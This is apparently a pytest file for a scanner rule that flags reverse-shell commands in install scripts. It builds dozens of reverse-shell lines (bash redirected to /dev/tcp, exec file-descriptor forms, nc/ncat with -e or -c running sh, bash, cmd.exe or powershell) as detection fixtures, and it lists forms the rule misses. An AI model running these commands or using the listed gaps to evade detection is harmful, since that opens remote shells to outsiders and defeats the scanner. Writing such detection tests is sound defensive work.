"""SCAN-NET-003 reads up to six options of a shell, and netcat with its program glued to the flag
(final review, RULES-5).

Forms 0 to 2 read at most three short options between the shell and what it is connected to, and
form 3 needed a blank after `-e` or `-c`. One more word turned a `DO_NOT_INSTALL` line into
`SAFE`: `bash --norc -i >& /dev/tcp/H/P 0>&1` and `nc -e/bin/sh H P` (which getopt reads as `-e`
with the program `/bin/sh`). Now:

- an option of a shell is a dash or two dashes and letters (`-i`, `-li`, `--norc`, `--login`,
  `--noprofile`), up to six of them, of either kind in any mix, in forms 0, 1 and 2 (and in the
  pipe form of 2);
- the program after `-e` or `-c` of `nc`, `ncat` and `netcat` may follow the flag without a blank
  (`-e/bin/sh`, `-esh`, `-e'/bin/sh'`); the letters of the flag are case-exact as before, and the
  program is still a shell as a whole word (`bashful` is not one).

A hostname that starts like a shell (`sh.example.com`) is read as a program only after `-e` or
`-c`, as it always was; without the flag it is a host. What stays unread is in `KNOWN_UNREAD`: an
option that has an argument of its own (`-o posix`, `--rcfile FILE`), the `+x` form, an option with
a dash inside its name (`--init-file`), and a command string (`-c 'bash -i'`) before the redirect.

Every line is joined from parts at run time. The classes of characters and the repeats of the new
places are held by slots and counts.
"""

from pathlib import Path
from typing import Final

import pytest

from tests.security.char_set_helpers import (
    BLANKS,
    HOLE,
    LETTERS,
    NAME_CHARS,
    Count,
    Slot,
    difference,
    repeats_read,
)
from tests.security.reverse_shell_helpers import CONSTANT, RULE_ID, readers, scan_script
from tests.security.test_rules_reverse_shell import (
    BASH,
    HOST,
    NC,
    NCAT,
    NETCAT,
    PORT,
    SH,
    SURFACES,
    TCP,
    net_003,
    view_of,
)
from yakiire.security.models import Severity, Surface
from yakiire.security.rules import patterns

DEVICE: Final = f"{TCP}{HOST}/{PORT}"
EXEC5: Final = f"exec 5<>{DEVICE}; "
MAX_OPTIONS: Final = 6
FORM_NETCAT: Final = 3

type Row = tuple[str, tuple[int, ...], str]  # a name, the forms that read the line, the line


def _short(count: int) -> str:
    return " ".join(f"-{letter}" for letter in "abcdefghij"[:count])


def _long(count: int) -> str:
    return " ".join(f"--{letter}" for letter in "abcdefghij"[:count])


OPTIONS: Final[tuple[Row, ...]] = (
    ("reviewed-long-option", (0,), f"{BASH} --norc -i >& {DEVICE} 0>&1"),
    ("reviewed-four-short-options", (0,), f"{BASH} -x -i -v -e >& {DEVICE} 0>&1"),
    ("a-long-option-alone", (0,), f"{BASH} --login >& {DEVICE}"),
    ("two-long-options", (0,), f"{BASH} --noprofile --norc -i >& {DEVICE} 0>&1"),
    ("posix", (0,), f"{SH} --posix >& {DEVICE}"),
    ("a-cluster-and-a-long-option", (0,), f"{BASH} -li --norc >& {DEVICE}"),
    ("five-short-options", (0,), f"{BASH} {_short(5)} >& {DEVICE}"),
    ("six-short-options", (0,), f"{BASH} {_short(6)} >& {DEVICE}"),
    ("six-long-options", (0,), f"{BASH} {_long(6)} >& {DEVICE}"),
    ("three-short-and-three-long", (0,), f"{BASH} -i -l -x --norc --login --noprofile >& {DEVICE}"),
    ("long-and-short-alternating", (0,), f"{BASH} --a -b --c -d --e -f >& {DEVICE}"),
    ("six-short-options-no-blank-before-the-redirect", (0,), f"{BASH} {_short(6)}>& {DEVICE}"),
    ("six-options-and-a-numbered-redirect", (0,), f"{BASH} {_short(6)} 5>{DEVICE}"),
    ("a-udp-device", (0,), f"{BASH} --norc -i >& /dev/udp/{HOST}/{PORT}"),
    ("a-path-and-options", (0,), f"/bin/{BASH} --norc --noprofile -i >& {DEVICE}"),
    ("a-shell-in-a-command-string", (0,), f"{BASH} -c '{BASH} --norc -i >& {DEVICE} 0>&1'"),
    ("form-1-long-option", (1,), f"{SH} --norc <&3 >&3"),
    ("form-1-six-short-options", (1,), f"{SH} {_short(6)} <&3 >&3"),
    ("form-1-six-long-options-output-first", (1,), f"{BASH} {_long(6)} >&3 <&3"),
    ("form-1-mixed-options-and-three-streams", (1,), f"{BASH} --norc -i >&3 2>&3 <&3"),
    ("form-1-no-blank-after-six-options", (1,), f"{SH} {_short(6)}<&3>&3"),
    ("form-2-long-option", (2,), f"{EXEC5}{SH} --norc <&5"),
    ("form-2-six-short-options", (2,), f"{EXEC5}{SH} {_short(6)} <&5"),
    ("form-2-six-long-options-and-an-output", (1, 2), f"{EXEC5}{SH} {_long(6)} >&5 <&5"),
    ("form-2-pipe-with-options", (2,), f"{EXEC5}cat <&5 | {BASH} --norc -i >&5"),
    ("form-2-pipe-with-six-options", (2,), f"{EXEC5}cat <&5 | {SH} {_short(6)} >&5"),
)

NETCAT_HITS: Final[tuple[Row, ...]] = (
    ("reviewed-attached-e", (3,), f"{NC} -e/bin/{SH} {HOST} {PORT}"),
    ("attached-c", (3,), f"{NC} -c/bin/{SH} {HOST} {PORT}"),
    ("attached-without-a-path", (3,), f"{NC} -e{SH} {HOST} {PORT}"),
    ("attached-bash", (3,), f"{NC} -e{BASH} {HOST} {PORT}"),
    ("attached-single-quotes", (3,), f"{NC} -e'/bin/{SH}' {HOST} {PORT}"),
    ("attached-double-quotes", (3,), f'{NC} -e"/bin/{SH}" {HOST} {PORT}'),
    ("attached-ncat", (3,), f"{NCAT} -e/bin/{BASH} {HOST} {PORT}"),
    ("attached-netcat-c", (3,), f"{NETCAT} -c/bin/{SH} {HOST} {PORT}"),
    ("attached-after-a-cluster", (3,), f"{NC} -lvnpe/bin/{SH}"),
    ("attached-after-the-host", (3,), f"{NC} {HOST} {PORT} -e/bin/{SH}"),
    ("attached-traditional", (3,), f"{NC}.traditional -e/bin/{SH} {HOST} {PORT}"),
    ("attached-openbsd", (3,), f"{NC}.openbsd -c/bin/{SH} {HOST} {PORT}"),
    ("attached-windows-shell", (3,), f"{NC} -ecmd.exe {HOST} {PORT}"),
    ("attached-powershell", (3,), f"{NCAT} -epowershell {HOST} {PORT}"),
    ("attached-zsh", (3,), f"{NC} -e/usr/bin/zsh {HOST} {PORT}"),
    ("attached-ksh", (3,), f"{NC} -eksh {HOST} {PORT}"),
    ("attached-through-sudo", (3,), f"sudo {NC} -e/bin/{SH} {HOST} {PORT}"),
    ("attached-by-a-path", (3,), f"/usr/bin/{NC} -e/bin/{SH} {HOST} {PORT}"),
    ("attached-with-a-tab-before-the-flag", (3,), f"{NC}\t-e/bin/{SH} {HOST} {PORT}"),
    ("attached-and-long-path", (3,), f"{NC} -e/opt/my-app.d/bin/{SH} {HOST} {PORT}"),
    ("attached-the-letter-c-before-the-flag", (3,), f"{NC} -vnc/bin/{SH} {HOST} {PORT}"),
    ("still-with-a-blank", (3,), f"{NC} -e /bin/{SH} {HOST} {PORT}"),
    ("still-with-two-blanks-and-a-tab", (3,), f"{NC} -e \t /bin/{SH} {HOST} {PORT}"),
)

CLEAN: Final[tuple[tuple[str, str], ...]] = (
    ("capital-e-attached", f"{NC} -E/bin/{SH} {HOST} {PORT}"),
    ("capital-c-attached", f"{NC} -C/bin/{SH} {HOST} {PORT}"),
    ("attached-shell-continues", f"{NC} -e/bin/{SH}x {HOST} {PORT}"),
    ("attached-shell-continues-with-a-dash", f"{NC} -e/bin/{SH}-x {HOST} {PORT}"),
    ("attached-word-that-starts-like-a-shell", f"{NC} -e{BASH}ful {HOST} {PORT}"),
    ("separate-word-that-starts-like-a-shell", f"{NC} -e {BASH}ful {HOST} {PORT}"),
    ("attached-program-that-is-no-shell", f"{NC} -e./payload {HOST} {PORT}"),
    ("attached-path-that-is-no-shell", f"{NC} -e/usr/bin/payload {HOST} {PORT}"),
    ("attached-a-doubled-prefix", f"{NC} -eaash {HOST} {PORT}"),
    ("hostname-after-a-flag-that-is-no-e-or-c", f"{NC} -z {SH}.example.com 80"),
    ("hostname-after-a-timeout", f"{NC} -w 3 -z {BASH}.example.com 22"),
    ("hostname-only", f"{NC} {SH}.example.com 80"),
    ("flag-with-a-letter-after-the-last", f"{NC} -ez /bin/{SH}"),
    ("port-flag-attached", f"{NC} -p4444 -l"),
    ("echo-flag-attached", f"echo -e/bin/{SH}"),
    ("a-function", f"func -e/bin/{SH}"),
    ("a-longer-command", f"my{NC} -e/bin/{SH} {HOST} {PORT}"),
    ("a-dashed-command", f"{NC}-x -e/bin/{SH} {HOST} {PORT}"),
    ("the-flag-alone", f"{NC} -e"),
    ("the-flag-and-a-host", f"{NC} -e {HOST} {PORT}"),
    ("a-pipe-between", f"{NC} {HOST} {PORT} | -e/bin/{SH}"),
    ("a-semicolon-between", f"{NC} {HOST} {PORT}; echo -e/bin/{SH}"),
    ("an-ampersand-between", f"{NC} {HOST} {PORT} & echo -e/bin/{SH}"),
    ("a-doubled-quote", f"{NC} -e''/bin/{SH} {HOST} {PORT}"),
)

# options that the shell takes but that the rule does not count: more than six, a third dash, a
# dash alone, a digit, a glued dash, a script word
LIMITS: Final[tuple[tuple[str, str], ...]] = (
    ("seven-short-options", f"{BASH} {_short(7)} >& {DEVICE}"),
    ("seven-long-options", f"{BASH} {_long(7)} >& {DEVICE}"),
    ("seven-mixed-options", f"{BASH} -a -b -c --d --e --f --g >& {DEVICE}"),
    ("a-third-dash", f"{BASH} ---a >& {DEVICE}"),
    ("a-dash-alone", f"{BASH} - >& {DEVICE}"),
    ("two-dashes-alone", f"{BASH} -- >& {DEVICE}"),
    ("a-script-word", f"{BASH} script >& {DEVICE}"),
    ("a-glued-dash", f"{BASH} -i-l >& {DEVICE}"),
    ("form-1-seven-short-options", f"{SH} {_short(7)} <&3 >&3"),
    ("form-1-seven-long-options-output-first", f"{SH} {_long(7)} >&3 <&3"),
    ("form-2-seven-short-options", f"{EXEC5}{SH} {_short(7)} <&5"),
    ("form-2-pipe-with-seven-options", f"{EXEC5}cat <&5 | {SH} {_short(7)} >&5"),
)

# the forms that SECURITY.md names as not read: an option with an argument of its own, the `+x`
# form, a dash inside the name of a long option, and a command string before the redirect
KNOWN_UNREAD: Final[tuple[tuple[str, str], ...]] = (
    ("an-option-with-an-argument", f"{BASH} -o posix >& {DEVICE}"),
    ("a-plus-option", f"{BASH} +x >& {DEVICE}"),
    ("a-file-argument", f"{BASH} --rcfile x >& {DEVICE}"),
    ("a-dash-inside-a-name", f"{BASH} --init-file >& {DEVICE}"),
    ("a-command-string", f"{BASH} -c 'bash -i' >& {DEVICE} 0>&1"),
    ("a-command-string-form-1", f"{SH} -c 'id' <&3 >&3"),
)

SCRIPTS: Final[tuple[tuple[str, str], ...]] = (
    ("reviewed-long-option", OPTIONS[0][2]),
    ("reviewed-four-short-options", OPTIONS[1][2]),
    ("reviewed-attached-e", NETCAT_HITS[0][2]),
    ("attached-quotes", NETCAT_HITS[4][2]),
)
HITS: Final = (*OPTIONS, *NETCAT_HITS)


def _ids(rows: tuple[Row, ...] | tuple[tuple[str, str], ...]) -> list[str]:
    return [row[0] for row in rows]


def _severity(surface: Surface) -> Severity:
    return Severity.CRITICAL if surface == "code" else Severity.MEDIUM


@pytest.mark.parametrize(("name", "forms", "line"), HITS, ids=_ids(HITS))
def test_up_to_six_options_and_a_glued_program_are_read_by_their_forms(
    name: str, forms: tuple[int, ...], line: str
) -> None:
    assert readers(line) == list(forms)


@pytest.mark.parametrize(("name", "line"), [*CLEAN, *LIMITS], ids=_ids((*CLEAN, *LIMITS)))
def test_a_neighbour_that_is_no_reverse_shell_or_past_a_limit_is_read_by_no_form(
    name: str, line: str
) -> None:
    assert readers(line) == []


@pytest.mark.parametrize(("name", "line"), KNOWN_UNREAD, ids=_ids(KNOWN_UNREAD))
def test_what_the_documents_say_the_rule_does_not_read_is_no_hit(name: str, line: str) -> None:
    assert readers(line) == []


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(("name", "forms", "line"), HITS, ids=_ids(HITS))
def test_each_hit_is_one_finding_critical_in_code_and_medium_elsewhere(
    name: str, forms: tuple[int, ...], line: str, surface: Surface
) -> None:
    (found,) = net_003(view_of(line, surface))
    assert (found.rule_id, found.severity, found.line) == (RULE_ID, _severity(surface), 1)


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(
    ("name", "line"),
    [*CLEAN, *LIMITS, *KNOWN_UNREAD],
    ids=_ids((*CLEAN, *LIMITS, *KNOWN_UNREAD)),
)
def test_no_surface_reads_a_clean_line_a_limit_or_a_known_miss(
    name: str, line: str, surface: Surface
) -> None:
    assert net_003(view_of(line, surface)) == ()


@pytest.mark.parametrize(("name", "line"), SCRIPTS, ids=_ids(SCRIPTS))
def test_a_script_with_the_reviewed_line_is_do_not_install(
    tmp_path: Path, name: str, line: str
) -> None:
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (1, "DO_NOT_INSTALL")
    assert RULE_ID in rule_ids


@pytest.mark.parametrize(
    "name", ["seven-short-options", "hostname-only", "attached-word-that-starts-like-a-shell"]
)
def test_a_script_past_a_limit_or_with_a_host_that_starts_like_a_shell_is_not_flagged(
    tmp_path: Path, name: str
) -> None:
    line = dict([*CLEAN, *LIMITS])[name]
    _, _, rule_ids = scan_script(tmp_path, line)
    assert RULE_ID not in rule_ids


def test_a_hostname_that_starts_like_a_shell_is_a_program_only_after_e_or_c() -> None:
    """After `-e` or `-c` the word is the program, with a blank before it as without one."""
    assert readers(f"{NC} -e {SH}.example.com 80") == [FORM_NETCAT]
    assert readers(f"{NC} -z {SH}.example.com 80") == []


# --- the classes of characters and the repeats of the new places -------------------------------

# the five places where the options of a shell stand: (form, what comes before them, what follows)
PLACES: Final[tuple[tuple[int, str, str], ...]] = (
    (0, BASH, f">& {DEVICE}"),
    (1, BASH, "<&3 >&3"),
    (1, BASH, ">&3 <&3"),
    (2, f"{EXEC5}{BASH}", "<&5"),
    (2, f"{EXEC5}cat <&5 | {BASH}", ">&5"),
)
PLACE_IDS: Final = [f"{form}: {head[-12:]} .. {tail[:12]}" for form, head, tail in PLACES]
ONE_TO_SIX: Final = tuple(range(MAX_OPTIONS + 1))


def _slots(form: int, head: str, tail: str) -> tuple[Slot, ...]:
    return (
        Slot(
            form,
            "the second character of an option",
            f"{head} -{HOLE}a {tail}",
            LETTERS + "-",
        ),
        Slot(form, "a letter after two dashes", f"{head} --{HOLE} {tail}", LETTERS),
        Slot(
            form,
            "the next letter of a long option",
            f"{head} --a{HOLE} {tail}",
            LETTERS + BLANKS,
        ),
        Slot(form, "before a long option", f"{head}{HOLE}--a {tail}", BLANKS),
        Slot(form, "between two long options", f"{head} --a{HOLE}--b {tail}", BLANKS),
    )


def _counts(form: int, head: str, tail: str) -> tuple[Count, ...]:
    template = f"{head}{HOLE} {tail}"
    return (
        Count(form, "short options", template, " -a", ONE_TO_SIX),
        Count(form, "long options", template, " --a", ONE_TO_SIX),
        Count(form, "short and long options", template, " -a --a", (0, 1, 2, 3)),
    )


@pytest.mark.parametrize(("form", "head", "tail"), PLACES, ids=PLACE_IDS)
def test_a_character_of_an_option_is_read_only_where_the_class_lists_it(
    form: int, head: str, tail: str
) -> None:
    pattern = patterns.compiled(CONSTANT)[form]
    for slot in _slots(form, head, tail):
        assert difference(pattern, slot) == ("", ""), slot.name


@pytest.mark.parametrize(("form", "head", "tail"), PLACES, ids=PLACE_IDS)
def test_options_of_either_kind_are_read_up_to_six_in_all(form: int, head: str, tail: str) -> None:
    pattern = patterns.compiled(CONSTANT)[form]
    for count in _counts(form, head, tail):
        assert repeats_read(pattern, count) == count.reads, count.name


def test_the_program_of_netcat_may_follow_its_flag_with_no_blank_and_only_so() -> None:
    """After `-e` any character that can start a program is read, and no other."""
    reads = BLANKS + "\"'/.-" + NAME_CHARS
    slot = Slot(FORM_NETCAT, "after the flag", f"{NC} -e{HOLE}/bin/{SH}", reads)
    assert difference(patterns.compiled(CONSTANT)[FORM_NETCAT], slot) == ("", "")
    other = Slot(FORM_NETCAT, "after -c", f"{NC} -c{HOLE}/bin/{SH}", reads)
    assert difference(patterns.compiled(CONSTANT)[FORM_NETCAT], other) == ("", "")
